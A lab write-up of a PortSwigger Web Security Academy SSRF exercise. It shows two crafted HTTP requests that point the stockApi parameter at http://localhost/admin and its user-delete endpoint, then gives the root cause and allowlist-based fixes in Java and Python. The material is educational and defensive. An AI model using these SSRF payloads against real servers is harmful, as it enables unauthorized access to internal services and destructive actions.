# Lab: Basic SSRF against the local server

- **Platform:** PortSwigger Web Security Academy
- **Category:** Server-Side Request Forgery (SSRF)
- **Difficulty:** Apprentice
- **Date:** 2026-12-30

> **Disclaimer:** All labs documented in this file are intentionally vulnerable, sandboxed environments provided by PortSwigger for educational purposes.

---

## 1. Objective

Exploit the stock-check feature to make the server send a request to its own internal admin interface (`http://localhost/admin`) and delete the user `carlos`.

---

## 2. Reconnaissance & Enumeration

- **Endpoint discovered:** `POST /product/stock`
- **Parameter of interest:** `stockApi`
- **Observations:** When checking stock on a product page, the client sends a full URL in the `stockApi` parameter (e.g., `http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1`). The server appears to fetch this URL on the backend and return the response directly.

---

## 3. Exploitation (Burp Suite PoC)

1. Open any product page and click **Check stock**.
2. In Burp Suite, go to **Proxy → HTTP history**, find the `POST /product/stock` request, and send it to **Repeater**.
3. Modify the `stockApi` parameter in the request body to access the local admin panel:

```http
POST /product/stock HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

stockApi=http://localhost/admin
```

4. Send the request. The server returns the HTML of the internal admin interface. Inspecting the response reveals the delete endpoint for `carlos`: `/admin/delete?username=carlos`.
5. Update `stockApi` to trigger the delete action:

```http
POST /product/stock HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

stockApi=http://localhost/admin/delete?username=carlos
```

6. Send the request. The server returns a `302 Found` (or redirects to `/admin`), confirming `carlos` has been deleted and the lab is solved.

---

## 4. Root Cause

The backend fetches an arbitrary URL supplied directly by the user (`stockApi`) without validating the destination host, scheme, or IP address. Because the request originates from the server itself, it bypasses external network restrictions and reaches internal services listening on `localhost` (`127.0.0.1`).

---

## 5. Remediation (Secure Code)

Never pass raw user-supplied URLs directly to server-side HTTP clients. Use an **allowlist** of permitted hostnames/domains (or resolve the DNS and block private/loopback IP ranges before making the request).

### Java / Spring Boot

```java
import java.net.URI;
import java.util.Set;

private static final Set<String> ALLOWED_HOSTS = Set.of("stock.weliketoshop.net");

public String checkStock(String stockApiUrl) {
    URI uri = URI.create(stockApiUrl);
    String scheme = uri.getScheme();
    String host = uri.getHost();

    if (scheme == null || !scheme.equalsIgnoreCase("https") ||
        host == null || !ALLOWED_HOSTS.contains(host.toLowerCase())) {
        throw new IllegalArgumentException("Disallowed target URL");
    }

    // Safe to proceed with HTTP client using the validated URI
    return restTemplate.getForObject(uri, String.class);
}
```

### Python / FastAPI

```python
from urllib.parse import urlparse
from fastapi import HTTPException
import httpx

ALLOWED_HOSTS = {"stock.weliketoshop.net"}

async def check_stock(stock_api_url: str):
    parsed = urlparse(stock_api_url)
    if parsed.scheme != "https" or parsed.hostname not in ALLOWED_HOSTS:
        raise HTTPException(status_code=400, detail="Disallowed target URL")

    async with httpx.AsyncClient() as client:
        resp = await client.get(stock_api_url, follow_redirects=False)
        return resp.text
```

---

## 6. Key Takeaways

- Any feature that fetches a URL on behalf of the user (stock checks, webhooks, PDF generators, image importers) is a prime SSRF target.
- Server-side requests run inside the internal network trust boundary, letting attackers hit `localhost` (`127.0.0.1`) or cloud metadata endpoints (`169.254.169.254`).
- Defense relies on strict **allowlisting** of domains and schemes—and disabling automatic HTTP redirects (`follow_redirects=False`) so an allowed URL cannot bounce the request to `localhost`.